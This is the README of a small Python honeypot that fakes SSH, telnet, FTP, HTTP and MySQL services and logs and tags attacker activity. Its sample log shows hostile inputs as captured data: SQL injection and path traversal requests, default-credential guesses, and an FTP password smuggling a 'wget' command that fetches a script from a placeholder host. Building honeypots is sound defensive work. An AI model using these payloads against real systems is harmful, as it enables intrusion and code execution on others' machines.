# trapdoor

small honeypot in python. it runs fake ssh, telnet, ftp, http and mysql services and logs everything that connects to them: login attempts, passwords, scanner fingerprints, web requests etc.

none of the services are real, nothing anyone sends gets executed. it just answers enough to look legit and writes it all down.

single file, no dependencies.

## example

this is from testing it locally against myself:

```
03:00:44  127.0.0.1   http    GET /.env [ENV_HUNTER, SCANNER]
03:00:44  127.0.0.1   http    GET /index.php?id=1'%20OR%201=1--%20 [SQLI, SCANNER]
03:00:44  127.0.0.1   http    GET /../../etc/passwd [PATH_TRAVERSAL, SCANNER]
03:00:44  127.0.0.1   http    POST /login  body='user=admin&pass=admin123' [BRUTE_FORCE, DEFAULT_CREDS]
03:00:45  127.0.0.1   ssh     client: SSH-2.0-libssh_0.9.6 [SCANNER]
03:00:46  127.0.0.1   telnet  tried 'root' / 'toor' [BRUTE_FORCE, DEFAULT_CREDS]
03:00:47  127.0.0.1   telnet  tried 'pi' / 'raspberry' [BRUTE_FORCE, DEFAULT_CREDS]
03:00:54  127.0.0.1   ftp     tried 'anonymous' / ';wget http://x/a.sh' [BRUTE_FORCE, RCE_ATTEMPT]
03:00:59  127.0.0.1   mysql   login as 'sa' [BRUTE_FORCE]
```

## services

| service | port | what it does |
|---|---|---|
| ssh | 2222 | sends an OpenSSH banner and logs the client version (good for spotting scanners/tools) |
| telnet | 2323 | ubuntu style login prompt, logs every username/password, always fails |
| ftp | 2121 | vsftpd banner, logs USER/PASS |
| http | 8080 | returns the same fake admin login page for every path, logs method, path, user agent and POST body |
| mysql | 3306 | sends a mysql 8 greeting packet and logs the username from the login attempt |

## tags

each event gets tagged based on what it looks like:

- `SCANNER` - known tools in the user agent / ssh client string (nmap, masscan, zgrab, sqlmap, nikto...)
- `BRUTE_FORCE`, `DEFAULT_CREDS` - login attempts, and whether they used common defaults like root/admin/123456
- `SQLI`, `XSS`, `PATH_TRAVERSAL`, `RCE_ATTEMPT` - payloads in urls, bodies or login fields (url encoded ones get decoded first)
- `ENV_HUNTER`, `WP_ENJOYER`, `ADMIN_HUNTER` - people looking for .env files, wordpress, admin panels

## usage

```bash
python3 trapdoor.py                    # all services
python3 trapdoor.py --only ssh http    # just some of them
python3 trapdoor.py --ssh-port 22      # ports under 1024 need sudo
python3 trapdoor.py --stats            # summary: top ips, passwords, paths, tags
```

events are saved to `trapdoor.jsonl`, one json object per line, so it can be loaded into splunk/elastic or whatever later.

## notes

- reads are capped at 2KB and clients get dropped after 20s idle, max 200 connections at a time
- control characters are stripped before printing so nobody can inject terminal escape codes through the logs
- failed logins have a 1.5s delay

best run on a vps or a vm you don't care about, not your main machine. and only on stuff you own obviously.

## todo

- deploy it on a vps for a while and put real stats here
- geoip lookup for the ips
- maybe a small web dashboard
